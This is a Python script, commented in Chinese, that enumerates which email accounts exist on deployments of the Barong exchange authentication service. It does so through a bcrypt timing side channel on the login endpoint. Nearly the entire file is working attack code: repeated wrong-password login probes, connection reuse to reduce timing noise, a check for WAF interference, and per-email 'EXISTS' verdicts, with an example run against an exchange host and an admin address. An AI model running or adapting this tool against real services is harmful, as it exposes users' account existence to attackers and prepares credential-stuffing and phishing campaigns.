#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Barong (/api/v2/barong/identity/sessions) bcrypt 计时侧信道账号存在性枚举
用法:
    python3 barong_bcrypt_timing_enum.py https://exchange.ex5.com admin@ex5.com a@ex5.com b@ex5.com
    python3 barong_bcrypt_timing_enum.py https://host --rounds 12 --min 8 admin@host
判据:
    median(target) - median(baseline) >= DELTA_MS  -> 账号存在
    差值 < INCONCLUSIVE_MS                          -> 无法判定（不是"不存在"）
原理:
    存在账号才执行 bcrypt(cost=12) 校验, 约 240ms; 不存在直接返回。
    两条路径 HTTP 状态码与 body 完全一致, 只能靠耗时区分。
"""
import sys
import time
import json
import random
import statistics

import requests

DEFAULT_ROUNDS = 12
MIN_SAMPLES = 8
DELTA_MS = 150.0          # 判存在的阈值
INCONCLUSIVE_MS = 100.0   # 低于此差值不下结论
WARMUP_DROPS = 1          # 每邮箱丢弃前 N 个样本(连接/缓存预热)
WRONG_PASSWORDS = ["WrongPass!2026x", "Zz!Q9x#2026"]

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"


def make_baselines(domain):
    """随机、确定不会真实存在的一次性邮箱, 用于建立"不存在"基线"""
    return [
        "zz_noacct_a9f3c1@%s" % domain,
        "zz_noacct_b7d2e4@%s" % domain,
        "zz_noacct_c1e8f0@%s" % domain,
    ]


def probe(sess, endpoint, email, password):
    t0 = time.perf_counter()
    try:
        r = sess.post(
            endpoint,
            json={"email": email, "password": password},
            headers={"Content-Type": "application/json", "User-Agent": UA},
            timeout=30,
        )
        dt = (time.perf_counter() - t0) * 1000.0
        return {"email": email, "ms": round(dt, 1), "status": r.status_code, "body": r.text[:200]}
    except Exception as e:  # noqa: BLE001
        dt = (time.perf_counter() - t0) * 1000.0
        return {"email": email, "ms": round(dt, 1), "status": -1, "body": "ERR:%s" % e}


def summarize(samples):
    """去极值后取中位数: 丢弃 > 3x 中位数的样本 (CDN/GC 抖动)"""
    vals = [s["ms"] for s in samples]
    if not vals:
        return None
    med = statistics.median(vals)
    trimmed = [v for v in vals if v <= med * 3]
    return {
        "n": len(vals),
        "n_used": len(trimmed),
        "median": round(statistics.median(trimmed), 1),
        "min": round(min(trimmed), 1),
        "max": round(max(trimmed), 1),
    }


def main():
    args = [a for a in sys.argv[1:]]
    rounds, min_samples, positional = DEFAULT_ROUNDS, MIN_SAMPLES, []
    i = 0
    while i < len(args):
        if args[i] == "--rounds":
            rounds = int(args[i + 1]); i += 2
        elif args[i] == "--min":
            min_samples = int(args[i + 1]); i += 2
        else:
            positional.append(args[i]); i += 1

    if not positional:
        print(__doc__)
        return 1

    base = positional[0].rstrip("/")
    endpoint = base + "/api/v2/barong/identity/sessions"
    targets = positional[1:]
    if not targets:
        print("[-] 至少给一个候选邮箱")
        return 1

    domain = base.split("//")[-1].split("/")[0].split(":")[0]
    baselines = make_baselines(domain)
    emails = baselines + targets
    samples = {e: [] for e in emails}

    # 关键: 持久 Session, 复用 TLS 连接, 否则握手抖动会淹没 240ms 信号
    sess = requests.Session()
    sess.headers.update({"User-Agent": UA})
    adapter = requests.adapters.HTTPAdapter(pool_connections=8, pool_maxsize=8)
    sess.mount("https://", adapter)
    sess.mount("http://", adapter)

    print("[*] endpoint = %s" % endpoint)
    print("[*] rounds=%d  min_samples=%d  baselines=%s" % (rounds, min_samples, baselines))

    # 热身, 并确认接口语义(必须是 401 invalid_params, 否则说明走到了别的分支)
    warm = probe(sess, endpoint, baselines[0], WRONG_PASSWORDS[0])
    print("[*] warmup: %s %sms %s" % (warm["status"], warm["ms"], warm["body"]))
    if warm["status"] in (403, 429) or "invalid_params" not in warm["body"]:
        print("[!] 语义不符: 期望 401 + identity.session.invalid_params。"
              "可能被 WAF/CDN 拦截, 或该部署返回文案不同, 计时结论不可用。")

    for r in range(rounds):
        order = emails[:]
        random.shuffle(order)          # 每轮随机交错, 消除轮次漂移
        for e in order:
            pw = random.choice(WRONG_PASSWORDS)
            samples[e].append(probe(sess, endpoint, e, pw))
        print("[*] round %d/%d done" % (r + 1, rounds))

    stats = {e: summarize(samples[e][WARMUP_DROPS:]) for e in emails}
    base_med = [stats[e]["median"] for e in baselines if stats[e] and stats[e]["n_used"] >= MIN_SAMPLES]
    if not base_med:
        print("[!] 基线样本不足, 增大 --rounds")
        return 1
    baseline = statistics.median(base_med)

    print("\n===== RESULT =====")
    print("baseline(不存在) median = %.1f ms" % baseline)
    print("%-42s %6s %8s %8s %s" % ("email", "n", "median", "delta", "verdict"))
    for e in emails:
        st = stats[e]
        if not st:
            print("%-42s %6s %8s %8s %s" % (e, 0, "-", "-", "NO DATA"))
            continue
        delta = st["median"] - baseline
        if e in baselines:
            verdict = "BASELINE"
        elif delta >= DELTA_MS:
            verdict = "EXISTS"
        elif delta < INCONCLUSIVE_MS:
            verdict = "INCONCLUSIVE"
        else:
            verdict = "SUSPECT(重测)"
        print("%-42s %6d %8.1f %+8.1f %s" % (e, st["n_used"], st["median"], delta, verdict))

    out = {"endpoint": endpoint, "baseline_ms": baseline, "stats": stats,
           "raw": samples, "generated_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    with open("barong_timing_raw.json", "w", encoding="utf-8") as f:
        json.dump(out, f, ensure_ascii=False, indent=2)
    print("\n[*] 原始样本已写入 barong_timing_raw.json")
    return 0


if __name__ == "__main__":
    sys.exit(main())
